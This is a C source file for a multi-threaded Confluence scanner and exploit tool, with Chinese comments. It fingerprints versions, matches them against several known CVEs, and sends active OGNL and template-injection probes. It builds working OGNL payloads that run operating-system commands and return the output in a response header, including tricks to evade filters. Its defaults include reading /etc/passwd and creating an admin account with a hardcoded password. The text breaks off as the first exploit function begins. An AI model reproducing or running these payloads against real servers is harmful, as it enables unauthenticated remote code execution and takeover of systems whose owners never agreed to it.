/*
 * confscan.c  —  Confluence 快速侦察 / 漏洞匹配 / 利用
 * ---------------------------------------------------------------------------
 * 用途：授权靶场、内网渗透比赛、自有资产评估。
 *      未经授权对他人系统使用属于违法行为。
 *
 * 特点：
 *   - 单文件、无第三方依赖（仅 Winsock2 / BSD socket）
 *   - 多线程并发，可一次扫一个网段
 *   - 版本指纹 -> CVE 自动匹配
 *   - 自适应超时：慢速 Java 应用自动放大超时，不会误判成「不是 Confluence」
 *   - 支持 Vulhub 的 3396 / 26084 / 26134 / 22515 / 22527 主动检测与利用
 *
 * 编译 (MinGW / Windows):
 *   gcc -O2 -o confscan.exe confscan.c -lws2_32
 * 编译 (Linux):
 *   gcc -O2 -o confscan confscan.c -lpthread
 *
 * 用法：
 *   confscan.exe -u http://10.10.20.90:8090
 *   confscan.exe -r 10.10.20.0/24 -p 8090,8080 -t 100
 *   confscan.exe -u http://10.10.20.90:8090 -e 26134 -c whoami
 *   confscan.exe -u http://10.10.20.90:8090 -e 22515
 * ---------------------------------------------------------------------------
 */

#define _CRT_SECURE_NO_WARNINGS
#define _WINSOCK_DEPRECATED_NO_WARNINGS

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <ctype.h>
#include <time.h>
#include <errno.h>

#ifdef _WIN32
#  include <winsock2.h>
#  include <ws2tcpip.h>
#  include <windows.h>
#  pragma comment(lib, "ws2_32.lib")
   typedef SOCKET      sock_t;
#  define CLOSESOCK     closesocket
#  define BADSOCK       INVALID_SOCKET
#else
#  include <sys/socket.h>
#  include <netinet/in.h>
#  include <arpa/inet.h>
#  include <netdb.h>
#  include <unistd.h>
#  include <fcntl.h>
#  include <pthread.h>
   typedef int         sock_t;
#  define CLOSESOCK     close
#  define BADSOCK       (-1)
#endif

#define VERSION_STR  "1.3"
#define MAXBODY      (2 * 1024 * 1024)
#define MAXHOST      256
#define MAXTARGETS   65536
#define REQMAX       65536

/* ------------------------------------------------------------------ */
/* 全局配置                                                            */
/* ------------------------------------------------------------------ */
typedef struct {
    int   timeout_ms;
    int   threads;
    int   verbose;           /* 1=常规  2=打印原始请求 */
    int   color;
    int   no_probe;          /* 跳过所有主动探测，利用时提速 */
    const char *exploit;     /* NULL / 3396 / 26084 / 26134 / 22515 / 22527 */
    const char *cmd;
    const char *file;
    const char *user;
    const char *pass;
} Config;

static Config g_cfg = { 3000, 50, 0, 1, 0, NULL, "id", "/etc/passwd", "confpwn", "P@ssw0rd123" };

#ifdef _WIN32
static CRITICAL_SECTION g_output_lock;
#else
static pthread_mutex_t g_output_lock = PTHREAD_MUTEX_INITIALIZER;
#endif

static void output_lock(void)
{
#ifdef _WIN32
    EnterCriticalSection(&g_output_lock);
#else
    pthread_mutex_lock(&g_output_lock);
#endif
}

static void output_unlock(void)
{
#ifdef _WIN32
    LeaveCriticalSection(&g_output_lock);
#else
    pthread_mutex_unlock(&g_output_lock);
#endif
}

static int strnicmp_impl(const char *a, const char *b, size_t n);
static int parse_url(const char *url, char *host, size_t hsz, int *port);

/* ------------------------------------------------------------------ */
/* 输出                                                                */
/* ------------------------------------------------------------------ */
static void enable_vt(void)
{
#ifdef _WIN32
    HANDLE h = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD  m = 0;
    if (GetConsoleMode(h, &m))
        SetConsoleMode(h, m | 0x0004);
#endif
}

#define C_RST  "\x1b[0m"
#define C_RED  "\x1b[1;31m"
#define C_GRN  "\x1b[1;32m"
#define C_YEL  "\x1b[1;33m"
#define C_CYN  "\x1b[1;36m"
#define C_DIM  "\x1b[2m"

static const char *col(const char *c)
{
    return g_cfg.color ? c : "";
}

static void log_info(const char *fmt, ...)
{
    va_list ap;
    printf("%s[*]%s ", col(C_CYN), col(C_RST));
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    printf("\n");
    fflush(stdout);
}

/* ------------------------------------------------------------------ */
/* 字符串工具                                                          */
/* ------------------------------------------------------------------ */
static int strnicmp_impl(const char *a, const char *b, size_t n)
{
    size_t i;
    for (i = 0; i < n; i++) {
        int ca = tolower((unsigned char)a[i]);
        int cb = tolower((unsigned char)b[i]);
        if (ca != cb) return ca - cb;
        if (!ca) return 0;
    }
    return 0;
}

static const char *stristr_(const char *hay, const char *needle)
{
    size_t nl = strlen(needle);
    if (!nl) return hay;
    for (; *hay; hay++)
        if (strnicmp_impl(hay, needle, nl) == 0) return hay;
    return NULL;
}

static void url_encode(const char *in, char *out, size_t outsz)
{
    static const char *hex = "0123456789ABCDEF";
    size_t o = 0;
    for (; *in && o + 4 < outsz; in++) {
        unsigned char c = (unsigned char)*in;
        if (isalnum(c) || c == '-' || c == '_' || c == '.' || c == '~') {
            out[o++] = (char)c;
        } else if (c == ' ') {
            out[o++] = '%'; out[o++] = '2'; out[o++] = '0';
        } else {
            out[o++] = '%';
            out[o++] = hex[c >> 4];
            out[o++] = hex[c & 0x0F];
        }
    }
    out[o] = 0;
}

/* ------------------------------------------------------------------ */
/* HTTP 客户端                                                         */
/* ------------------------------------------------------------------ */
typedef struct {
    int    ok;
    int    status;
    char  *raw;
    size_t rawlen;
    size_t hdrlen;
} HttpResponse;

static void resp_free(HttpResponse *r)
{
    if (r->raw) free(r->raw);
    memset(r, 0, sizeof(*r));
}

static int set_nonblock(sock_t fd, int nb)
{
#ifdef _WIN32
    u_long mode = nb ? 1u : 0u;
    return ioctlsocket(fd, FIONBIO, &mode);
#else
    int fl = fcntl(fd, F_GETFL, 0);
    if (fl < 0) return -1;
    return fcntl(fd, F_SETFL, nb ? (fl | O_NONBLOCK) : (fl & ~O_NONBLOCK));
#endif
}

/* 带超时的 TCP 连接 */
static sock_t tcp_connect(const char *host, int port, int timeout_ms)
{
    struct addrinfo hints, *res = NULL, *p;
    char portstr[16];
    sock_t fd = BADSOCK;

    memset(&hints, 0, sizeof(hints));
    hints.ai_family   = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    snprintf(portstr, sizeof(portstr), "%d", port);

    if (getaddrinfo(host, portstr, &hints, &res) != 0)
        return BADSOCK;

    for (p = res; p; p = p->ai_next) {
        int connected = 0;

        fd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (fd == BADSOCK) continue;

        set_nonblock(fd, 1);
        if (connect(fd, p->ai_addr, (int)p->ai_addrlen) == 0) {
            connected = 1;
        } else {
            fd_set wfds, efds;
            struct timeval tv;
            int soerr = 0;
#ifdef _WIN32
            int slen = (int)sizeof(soerr);
#else
            socklen_t slen = sizeof(soerr);
#endif
            FD_ZERO(&wfds); FD_SET(fd, &wfds);
            FD_ZERO(&efds); FD_SET(fd, &efds);
            /* select 用的是 struct timeval，两个平台一致 */
            tv.tv_sec  = timeout_ms / 1000;
            tv.tv_usec = (timeout_ms % 1000) * 1000;

            if (select((int)fd + 1, NULL, &wfds, &efds, &tv) > 0 &&
                getsockopt(fd, SOL_SOCKET, SO_ERROR, (char *)&soerr, &slen) == 0 &&
                soerr == 0)
                connected = 1;
        }

        if (!connected) {
            CLOSESOCK(fd);
            fd = BADSOCK;
            continue;
        }

        set_nonblock(fd, 0);
        {
            /*
             * 平台差异，这里踩过坑：
             *   Windows 的 SO_RCVTIMEO / SO_SNDTIMEO 接收的是 DWORD 毫秒数，
             *   不是 struct timeval。若传 timeval{tv_sec=3}，Windows 会把它
             *   当成 3 毫秒读走前 4 字节 —— recv 立刻超时，慢速的 Confluence
             *   会被误判成「连上了但没数据」。
             *   Linux/BSD 才是 struct timeval。
             */
#ifdef _WIN32
            DWORD tmo = (DWORD)(timeout_ms > 0 ? timeout_ms : 1);
            setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, (const char *)&tmo, sizeof(tmo));
            setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, (const char *)&tmo, sizeof(tmo));
#else
            struct timeval tv;
            tv.tv_sec  = timeout_ms / 1000;
            tv.tv_usec = (timeout_ms % 1000) * 1000;
            setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, (const char *)&tv, sizeof(tv));
            setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, (const char *)&tv, sizeof(tv));
#endif
        }
        break;
    }
    freeaddrinfo(res);
    return fd;
}

static int send_all(sock_t fd, const char *buf, size_t len)
{
    size_t off = 0;
    while (off < len) {
        int n = send(fd, buf + off, (int)(len - off), 0);
        if (n <= 0) return -1;
        off += (size_t)n;
    }
    return 0;
}

static char *recv_all(sock_t fd, size_t *outlen)
{
    size_t cap = 16384, len = 0;
    char  *buf = (char *)malloc(cap);
    if (!buf) return NULL;

    for (;;) {
        int n;
        if (len + 4096 + 1 > cap) {
            char *nb;
            if (cap >= MAXBODY) break;
            cap *= 2;
            nb = (char *)realloc(buf, cap);
            if (!nb) break;
            buf = nb;
        }
        n = recv(fd, buf + len, (int)(cap - len - 1), 0);
        if (n <= 0) {
            if (g_cfg.verbose >= 2) {
#ifdef _WIN32
                fprintf(stderr, "[dbg] recv n=%d wsaerr=%d\n", n, WSAGetLastError());
#else
                fprintf(stderr, "[dbg] recv n=%d errno=%d\n", n, errno);
#endif
            }
            break;
        }
        len += (size_t)n;
    }
    buf[len] = 0;
    *outlen = len;
    return buf;
}

static int hdr_get(const char *raw, size_t hdrlen, const char *name, char *out, size_t outsz)
{
    const char *p = raw;
    size_t nlen = strlen(name);

    if (outsz) out[0] = 0;

    while (p && (size_t)(p - raw) < hdrlen) {
        const char *eol = strstr(p, "\r\n");
        if (!eol || (size_t)(eol - raw) > hdrlen) break;
        if ((size_t)(eol - p) > nlen && strnicmp_impl(p, name, nlen) == 0 && p[nlen] == ':') {
            const char *v = p + nlen + 1;
            size_t n;
            while (*v == ' ' || *v == '\t') v++;
            n = (size_t)(eol - v);
            if (n >= outsz) n = outsz - 1;
            if (outsz) { memcpy(out, v, n); out[n] = 0; }
            return 1;
        }
        p = eol + 2;
    }
    return 0;
}

static int http_req(const char *host, int port, const char *method, const char *path,
                    const char *extra, const char *body, int timeout_ms, HttpResponse *out)
{
    sock_t fd;
    char  *req;
    int    off = 0;
    char  *raw;
    size_t rawlen = 0;

    memset(out, 0, sizeof(*out));

    req = (char *)malloc(REQMAX);
    if (!req) return -1;

    off += snprintf(req + off, REQMAX - off,
                    "%s %s HTTP/1.1\r\n"
                    "Host: %s:%d\r\n"
                    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36\r\n"
                    "Accept: */*\r\n"
                    "Connection: close\r\n",
                    method, path, host, port);

    if (extra && off < REQMAX)
        off += snprintf(req + off, REQMAX - off, "%s", extra);

    if (body && off < REQMAX) {
        if (!extra || !stristr_(extra, "Content-Type:"))
            off += snprintf(req + off, REQMAX - off,
                            "Content-Type: application/x-www-form-urlencoded\r\n");
        if (off < REQMAX)
            off += snprintf(req + off, REQMAX - off,
                            "Content-Length: %d\r\n", (int)strlen(body));
    }

    if (off < REQMAX) off += snprintf(req + off, REQMAX - off, "\r\n");
    if (body && off < REQMAX) off += snprintf(req + off, REQMAX - off, "%s", body);

    if (off <= 0 || off >= REQMAX) { free(req); return -1; }

    fd = tcp_connect(host, port, timeout_ms);
    if (fd == BADSOCK) {
        if (g_cfg.verbose >= 2)
            fprintf(stderr, "[dbg] connect %s:%d FAILED\n", host, port);
        free(req);
        return -1;
    }

    if (g_cfg.verbose >= 2)
        fprintf(stderr, "[dbg] >>> %s:%d (tmo=%d)\n%.*s<<<\n", host, port, timeout_ms, off, req);

    if (send_all(fd, req, (size_t)off) != 0) {
        CLOSESOCK(fd);
        free(req);
        return -1;
    }
    free(req);

    raw = recv_all(fd, &rawlen);
    CLOSESOCK(fd);
    if (!raw) return -1;

    if (g_cfg.verbose >= 2)
        fprintf(stderr, "[dbg] <<< %zu bytes\n", rawlen);

    out->raw    = raw;
    out->rawlen = rawlen;
    out->ok     = 1;
    out->status = 0;
    if (rawlen > 5 && memcmp(raw, "HTTP/", 5) == 0) {
        const char *sp = strchr(raw, ' ');
        if (sp) out->status = atoi(sp + 1);
    }
    {
        const char *e = strstr(raw, "\r\n\r\n");
        out->hdrlen = e ? (size_t)(e - raw) + 4 : rawlen;
    }
    return 0;
}

/* 跟随 3xx */
static int http_follow(const char *host, int port, const char *method, const char *path,
                       const char *extra, const char *body, int timeout_ms, HttpResponse *out)
{
    char cur_host[MAXHOST];
    char cur_path[2048];
    char cur_method[8];
    int  cur_port = port;
    int  hop;

    snprintf(cur_host, sizeof(cur_host), "%s", host);
    snprintf(cur_path, sizeof(cur_path), "%s", path);
    snprintf(cur_method, sizeof(cur_method), "%s", method);

    for (hop = 0; hop < 4; hop++) {
        HttpResponse r;
        if (http_req(cur_host, cur_port, cur_method, cur_path, extra, body, timeout_ms, &r) != 0)
            return -1;

        if (!(r.status == 301 || r.status == 302 || r.status == 303 ||
              r.status == 307 || r.status == 308) || hop == 3) {
            *out = r;
            return 0;
        }

        {
            char loc[1024];
            if (!hdr_get(r.raw, r.hdrlen, "Location", loc, sizeof(loc)) || !loc[0]) {
                *out = r;
                return 0;
            }
            if (strstr(loc, "://")) {
                char next_host[MAXHOST];
                int next_port = -1;
                const char *slash;

                if (strncmp(loc, "http://", 7) != 0 ||
                    parse_url(loc, next_host, sizeof(next_host), &next_port) != 0) {
                    *out = r;
                    return 0;
                }
                snprintf(cur_host, sizeof(cur_host), "%s", next_host);
                cur_port = next_port > 0 ? next_port : 80;
                slash = strchr(loc + 7, '/');
                snprintf(cur_path, sizeof(cur_path), "%s", slash ? slash : "/");
            } else {
                snprintf(cur_path, sizeof(cur_path), "%s", loc);
            }
        }
        resp_free(&r);
        snprintf(cur_method, sizeof(cur_method), "GET");
        body = NULL;
    }
    return -1;
}

/* ------------------------------------------------------------------ */
/* 版本解析                                                            */
/* ------------------------------------------------------------------ */
static void ver_parse(const char *s, int *v)
{
    int i;
    v[0] = v[1] = v[2] = v[3] = 0;
    for (i = 0; i < 4; i++) {
        while (*s && !isdigit((unsigned char)*s)) s++;
        if (!*s) break;
        v[i] = atoi(s);
        while (*s && isdigit((unsigned char)*s)) s++;
        if (*s == '.') s++;
        else break;
    }
}

static int vcmp(const int *a, const int *b)
{
    int i;
    for (i = 0; i < 4; i++)
        if (a[i] != b[i]) return a[i] < b[i] ? -1 : 1;
    return 0;
}
static int vlt(const int *v, int a, int b, int c)
{
    int w[4]; w[0] = a; w[1] = b; w[2] = c; w[3] = 0;
    return vcmp(v, w) < 0;
}
static int vge(const int *v, int a, int b, int c)
{
    int w[4]; w[0] = a; w[1] = b; w[2] = c; w[3] = 0;
    return vcmp(v, w) >= 0;
}

static int extract_content_version(const char *content, char *out, size_t outsz)
{
    const char *q = content + 8;
    char quote = 0;
    char v[32];
    int i = 0;

    while (*q == ' ' || *q == '\t') q++;
    if (*q == '"' || *q == '\'') quote = *q++;
    while (*q && i < 31) {
        if (quote) {
            if (*q == quote) break;
        } else if (isspace((unsigned char)*q) || *q == '>' || *q == '"' || *q == '\'') {
            break;
        }
        v[i++] = *q++;
    }
    v[i] = 0;
    if (!isdigit((unsigned char)v[0]) || !strchr(v, '.')) return 0;
    snprintf(out, outsz, "%s", v);
    return 1;
}

static int extract_version(const char *raw, char *out, size_t outsz)
{
    const char *p;

    out[0] = 0;

    /* 1) ajs-version-number 附近的 content="x.y.z" */
    p = stristr_(raw, "ajs-version-number");
    if (p) {
        char win[700];
        size_t n = strlen(p) < 600 ? strlen(p) : 600;
        memcpy(win, p, n); win[n] = 0;
        {
            const char *c = stristr_(win, "content=");
            if (c && extract_content_version(c, out, outsz)) return 1;
        }
        if (p - raw > 200) {
            char win2[300];
            memcpy(win2, p - 200, 200); win2[200] = 0;
            {
                const char *c = stristr_(win2, "content=");
                if (c && extract_content_version(c, out, outsz)) return 1;
            }
        }
    }

    /* 2) "Confluence 7.13.6" */
    p = raw;
    while ((p = stristr_(p, "confluence")) != NULL) {
        const char *q = p + 10;
        int i = 0;
        char v[32];
        while (*q == ' ') q++;
        if (strnicmp_impl(q, "server", 6) == 0) q += 6;
        while (*q == ' ') q++;
        while ((isdigit((unsigned char)*q) || *q == '.') && i < 31) v[i++] = *q++;
        v[i] = 0;
        if (i >= 3 && strchr(v, '.')) { snprintf(out, outsz, "%s", v); return 1; }
        p += 10;
    }

    /* 3) JSON "version":"8.5.1" */
    p = stristr_(raw, "\"version\"");
    if (p) {
        const char *c = strchr(p, ':');
        if (c) {
            char v[32]; int i = 0;
            const char *q = c + 1;
            while (*q == ' ' || *q == '"') q++;
            while ((isdigit((unsigned char)*q) || *q == '.') && i < 31) v[i++] = *q++;
            v[i] = 0;
            if (strchr(v, '.')) { snprintf(out, outsz, "%s", v); return 1; }
        }
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* CVE 表                                                              */
/* ------------------------------------------------------------------ */
typedef int (*AffFn)(const int *v);

typedef struct {
    const char *id;
    const char *name;
    AffFn       aff;
} Cve;

static int aff_2019_3396(const int *v)
{
    return vlt(v,6,6,12) || (vge(v,6,7,0) && vlt(v,6,12,3)) ||
           (vge(v,6,13,0) && vlt(v,6,13,3)) || (vge(v,6,14,0) && vlt(v,6,14,2)) ||
           (vge(v,6,15,0) && vlt(v,6,15,1));
}
static int aff_2021_26084(const int *v)
{
    return vlt(v,6,13,23) || (vge(v,7,0,0) && vlt(v,7,4,11)) ||
           (vge(v,7,11,0) && vlt(v,7,11,6)) || (vge(v,7,12,0) && vlt(v,7,12,5)) ||
           (v[0]==7 && v[1]==13 && v[2]==0);
}
static int aff_2022_26134(const int *v)
{
    return vlt(v,7,4,17) || (vge(v,7,13,0) && vlt(v,7,13,7)) ||
           (vge(v,7,14,0) && vlt(v,7,14,3)) || (vge(v,7,15,0) && vlt(v,7,15,2)) ||
           (vge(v,7,16,0) && vlt(v,7,16,4)) || (vge(v,7,17,0) && vlt(v,7,17,4)) ||
           (vge(v,7,18,0) && vlt(v,7,18,1));
}
static int aff_2023_22515(const int *v)
{
    return vge(v,8,0,0) && vlt(v,8,5,2);
}
static int aff_2023_22518(const int *v)
{
    return vlt(v,7,19,16) || (vge(v,8,0,0) && vlt(v,8,3,4)) ||
           (vge(v,8,4,0) && vlt(v,8,4,4)) || (vge(v,8,5,0) && vlt(v,8,5,3));
}
static int aff_2023_22527(const int *v)
{
    return vge(v,8,0,0) && vlt(v,8,5,4);
}
static int aff_2024_21683(const int *v)
{
    return vge(v,8,0,0) && vlt(v,8,9,1);
}

static const Cve CVES[] = {
    { "CVE-2019-3396",  "Widget Connector SSTI -> RCE",         aff_2019_3396  },
    { "CVE-2021-26084", "OGNL Injection -> unauth RCE",         aff_2021_26084 },
    { "CVE-2022-26134", "OGNL Injection (URI) -> unauth RCE",   aff_2022_26134 },
    { "CVE-2023-22515", "Broken Access Control -> create admin", aff_2023_22515 },
    { "CVE-2023-22518", "Improper Authorization -> takeover",   aff_2023_22518 },
    { "CVE-2023-22527", "Template Injection -> unauth RCE",     aff_2023_22527 },
    { "CVE-2024-21683", "i18n import -> RCE (admin)",           aff_2024_21683 },
};
#define NCVES ((int)(sizeof(CVES)/sizeof(CVES[0])))

/* ------------------------------------------------------------------ */
/* 单目标结果                                                          */
/* ------------------------------------------------------------------ */
typedef struct {
    char host[MAXHOST];
    int  port;

    int    reachable;
    int    status;          /* 首个请求状态码，诊断用 */
    size_t bytes;           /* 首个请求字节数，诊断用 */
    int    eff_timeout;     /* 实测生效超时，慢机器自动放大 */
    int    is_confluence;
    char   server_type[16];
    char   version[32];
    int    ver_ok;

    int  anon;
    int  signup;
    int  setup_open;
    int  ognl26134;

    int  probe_done[NCVES];
    int  probe_ok[NCVES];
    int  cve_hit[NCVES];
} HostResult;

static int cve_hit_by_id(const HostResult *r, const char *id)
{
    int i;
    for (i = 0; i < NCVES; i++)
        if (strcmp(CVES[i].id, id) == 0) return r->cve_hit[i];
    return 0;
}

static int cve_index(const char *id)
{
    int i;
    for (i = 0; i < NCVES; i++)
        if (strcmp(CVES[i].id, id) == 0) return i;
    return -1;
}

static void mark_probe(HostResult *r, const char *id, int confirmed)
{
    int i = cve_index(id);
    if (i < 0) return;
    r->probe_done[i] = 1;
    r->probe_ok[i] = confirmed;
    if (confirmed) r->cve_hit[i] = 1;
}

/* ------------------------------------------------------------------ */
/* 主动探测                                                                */
/* ------------------------------------------------------------------ */
static void probe_3396(HostResult *r)
{
    static const char body[] =
        "{\"contentId\":\"786458\",\"macro\":{\"name\":\"widget\",\"body\":\"\","
        "\"params\":{\"url\":\"https://www.viddler.com/v/23464dc6\","
        "\"width\":\"1000\",\"height\":\"1000\",\"_template\":\"../web.xml\"}}}";
    char extra[512];
    HttpResponse resp;

    snprintf(extra, sizeof(extra),
             "Content-Type: application/json; charset=utf-8\r\n"
             "Referer: http://%s:%d/pages/resumedraft.action\r\n", r->host, r->port);
    if (http_req(r->host, r->port, "POST", "/rest/tinymce/1/macro/preview",
                 extra, body, r->eff_timeout, &resp) != 0)
        return;
    mark_probe(r, "CVE-2019-3396",
               resp.status == 200 && stristr_(resp.raw, "web-app") != NULL);
    resp_free(&resp);
}

static void probe_26084(HostResult *r)
{
    static const char *paths[] = {
        "/pages/doenterpagevariables.action",
        "/pages/createpage-entervariables.action"
    };
    char enc[256], body[320];
    int i, responded = 0;

    url_encode("\\u0027+{233*233}+\\u0027", enc, sizeof(enc));
    snprintf(body, sizeof(body), "queryString=%s", enc);
    for (i = 0; i < 2; i++) {
        HttpResponse resp;
        if (http_req(r->host, r->port, "POST", paths[i], NULL, body,
                     r->eff_timeout, &resp) != 0)
            continue;
        responded = 1;
        if (resp.status == 200 && stristr_(resp.raw, "54289")) {
            mark_probe(r, "CVE-2021-26084", 1);
            resp_free(&resp);
            return;
        }
        resp_free(&resp);
    }
    if (responded) mark_probe(r, "CVE-2021-26084", 0);
}

static void probe_26134(HostResult *r)
{
    char *enc, *path;
    HttpResponse resp;

    enc = (char *)malloc(2048);
    path = (char *)malloc(4096);
    if (!enc || !path) {
        free(enc);
        free(path);
        return;
    }
    url_encode("${@com.opensymphony.webwork.ServletActionContext@getResponse()"
               ".setHeader(\"X-Confscan\",\"1\")}", enc, 2048);
    snprintf(path, 4096, "/%s/", enc);
    if (http_req(r->host, r->port, "GET", path, NULL, NULL,
                 r->eff_timeout, &resp) == 0) {
        char value[64];
        r->ognl26134 = hdr_get(resp.raw, resp.hdrlen, "X-Confscan", value, sizeof(value)) &&
                       strcmp(value, "1") == 0;
        mark_probe(r, "CVE-2022-26134", r->ognl26134);
        resp_free(&resp);
    }
    free(enc);
    free(path);
}

static void probe_22527(HostResult *r)
{
    static const char label[] =
        "label=\\u0027%2b#request\\u005b\\u0027.KEY_velocity.struts2.context\\u0027\\u005d."
        "internalGet(\\u0027ognl\\u0027).findValue(#parameters.x,{})%2b\\u0027&x=";
    char enc[1024], body[1536], value[64];
    HttpResponse resp;

    url_encode("@org.apache.struts2.ServletActionContext@getResponse()"
               ".setHeader('X-Confscan','1')", enc, sizeof(enc));
    snprintf(body, sizeof(body), "%s%s", label, enc);
    if (http_req(r->host, r->port, "POST", "/template/aui/text-inline.vm",
                 NULL, body, r->eff_timeout, &resp) != 0)
        return;
    mark_probe(r, "CVE-2023-22527",
               hdr_get(resp.raw, resp.hdrlen, "X-Confscan", value, sizeof(value)) &&
               strcmp(value, "1") == 0);
    resp_free(&resp);
}

static void scan_host(HostResult *r)
{
    HttpResponse resp;
    char path[256];
    int  tmo;

    memset(r->cve_hit, 0, sizeof(r->cve_hit));

    tmo = g_cfg.timeout_ms;
    r->eff_timeout = tmo;

    if (http_follow(r->host, r->port, "GET", "/login.action", NULL, NULL, tmo, &resp) != 0)
        return;

    /*
     * Confluence 是重型 Java 应用，首字节可能很慢（实测有 6~7 秒的）。
     * 首次一个字节都没收到时放大 4 倍重试，成功后把放大值沿用给后续所有探针，
     * 否则后面的探针会全部被短超时误判成「没这功能」。
     */
    if (resp.rawlen == 0 && tmo < 60000) {
        int t2 = tmo * 4;
        if (t2 > 60000) t2 = 60000;
        resp_free(&resp);
        if (http_follow(r->host, r->port, "GET", "/login.action", NULL, NULL, t2, &resp) != 0)
            return;
        r->eff_timeout = t2;
        if (g_cfg.verbose)
            printf("%s[*]%s %s:%d slow host, timeout raised to %dms\n",
                   col(C_DIM), col(C_RST), r->host, r->port, t2);
    }
    tmo = r->eff_timeout;

    r->reachable = 1;
    r->status    = resp.status;
    r->bytes     = resp.rawlen;

    if (stristr_(resp.raw, "confluence") || stristr_(resp.raw, "ajs-version-number") ||
        stristr_(resp.raw, "atlassian") ||
        hdr_get(resp.raw, resp.hdrlen, "X-Confluence-Request-Time", path, sizeof(path)))
        r->is_confluence = 1;

    if (extract_version(resp.raw, r->version, sizeof(r->version))) {
        r->ver_ok = 1;
        r->is_confluence = 1;
    }

    if (stristr_(resp.raw, "data center"))
        snprintf(r->server_type, sizeof(r->server_type), "DataCenter");
    else
        snprintf(r->server_type, sizeof(r->server_type), "Server");

    resp_free(&resp);

    if (!r->is_confluence) return;

    /* 利用模式下可以跳过这些探测，省掉每条 6~7 秒的开销 */
    if (g_cfg.no_probe) goto version_match;

    /* 匿名访问 */
    if (http_req(r->host, r->port, "GET", "/rest/api/space?limit=1", NULL, NULL,
                 tmo, &resp) == 0) {
        if (resp.status == 200 && stristr_(resp.raw, "\"key\""))
            r->anon = 1;
        resp_free(&resp);
    }

    /* 开放注册 */
    if (http_req(r->host, r->port, "GET", "/signup.action", NULL, NULL,
                 tmo, &resp) == 0) {
        if (resp.status == 200 && stristr_(resp.raw, "signup"))
            r->signup = 1;
        resp_free(&resp);
    }

    /* setup 向导可达（CVE-2023-22515 前置） */
    if (http_req(r->host, r->port, "GET", "/setup/setupadministrator-start.action",
                 NULL, NULL, tmo, &resp) == 0) {
        /* 注意：补丁版也返回 200，但正文是 "Setup is already complete" */
        if (resp.status == 200 &&
            !stristr_(resp.raw, "already complete") &&
            (stristr_(resp.raw, "setup") || stristr_(resp.raw, "administrator")))
            r->setup_open = 1;
        resp_free(&resp);
    }

    probe_3396(r);
    probe_26084(r);
    probe_26134(r);
    probe_22527(r);

version_match:
    {
        int v[4], i;
        if (r->ver_ok) ver_parse(r->version, v);
        for (i = 0; i < NCVES; i++) {
            r->cve_hit[i] = r->ver_ok ? CVES[i].aff(v) : 0;
            if (r->probe_ok[i]) r->cve_hit[i] = 1;
        }
    }
}

/* ------------------------------------------------------------------ */
/* 漏洞利用                                                            */
/* ------------------------------------------------------------------ */
/* 发一个 OGNL 表达式，从 X-Cmd-Response 取回显 */
static int ognl_exec_once(HostResult *r, const char *expr, char *out, size_t outsz)
{
    char *enc, *path;
    HttpResponse resp;
    int ok = 0;

    enc  = (char *)malloc(16384);
    path = (char *)malloc(16600);
    if (!enc || !path) { free(enc); free(path); return 0; }

    url_encode(expr, enc, 16384);
    snprintf(path, 16600, "/%s/", enc);

    if (http_req(r->host, r->port, "GET", path, NULL, NULL, r->eff_timeout, &resp) == 0) {
        if (hdr_get(resp.raw, resp.hdrlen, "X-Cmd-Response", out, outsz))
            ok = 1;
        resp_free(&resp);
    }
    free(enc);
    free(path);
    return ok;
}

/*
 * 命令执行。必须准备多个 payload 变体：
 * 实测某台 7.13.2 上，commons-io 的 1 参 toString(InputStream) 已被移除，
 * 网上流传的经典 PoC 直接静默失败 —— 但 Runtime.exec 本身是成功的，
 * 换成 2 参 toString(stream,"UTF-8") 或手工读流立刻就能回显。
 */
/*
 * 把含 "/" 的命令渲染成 "a"+file.separator+"b" 的形式。
 *
 * 原因：Tomcat 默认拒绝 URL 路径里的 %2F（编码斜杠），只要命令里出现 "/"
 * （读 /etc/passwd、/flag 之类），整条表达式直接被 400 打回。
 * 用 @java.lang.System@getProperty("file.separator") 在服务端现场拼出 "/"，
 * payload 里就一个斜杠都不剩了。Linux 得 "/"，Windows 得 "\"。
 */
static void cmd_as_concat(const char *cmd, char *out, size_t outsz)
{
    const char *SEP = "@java.lang.System@getProperty(\"file.separator\")";
    size_t o = 0;
    const char *p = cmd;
    int first = 1;

    if (outsz) out[0] = 0;

    for (;;) {
        const char *slash = strchr(p, '/');
        size_t seg = slash ? (size_t)(slash - p) : strlen(p);
        size_t i;

        if (!first && o + 64 < outsz)
            o += (size_t)snprintf(out + o, outsz - o, "+%s+", SEP);

        if (o + 1 < outsz) out[o++] = '"';
        for (i = 0; i < seg && o + 4 < outsz; i++) {
            if (p[i] == '"' || p[i] == '\\') out[o++] = '\\';
            out[o++] = p[i];
        }
        if (o + 1 < outsz) out[o++] = '"';
        out[o] = 0;

        first = 0;
        if (!slash) break;
        p = slash + 1;
    }
}

static void make_exec_core(int variant, const char *arg, const char *response_class,
                           char *out, size_t outsz)
{
    switch (variant) {
    case 0:
        snprintf(out, outsz,
            "(#a=@org.apache.commons.io.IOUtils@toString("
            "@java.lang.Runtime@getRuntime().exec(%s)"
            ".getInputStream(),\"UTF-8\")).(@%s@getResponse()"
            ".setHeader(\"X-Cmd-Response\",#a))", arg, response_class);
        break;
    case 1:
        snprintf(out, outsz,
            "(#is=@java.lang.Runtime@getRuntime().exec(%s).getInputStream(),"
            "#b=new byte[8192],#n=#is.read(#b),#a=new java.lang.String(#b,0,#n))."
            "(@%s@getResponse().setHeader(\"X-Cmd-Response\",#a))",
            arg, response_class);
        break;
    default:
        snprintf(out, outsz,
            "(#a=@org.apache.commons.io.IOUtils@toString("
            "@java.lang.Runtime@getRuntime().exec(%s).getInputStream()))."
            "(@%s@getResponse().setHeader(\"X-Cmd-Response\",#a))",
            arg, response_class);
        break;
    }
}

static void command_argument(const char *cmd, char *out, size_t outsz)
{
    cmd_as_concat(cmd, out, outsz);
}

static int exploit_3396(HostResult *r, const char *file)
{
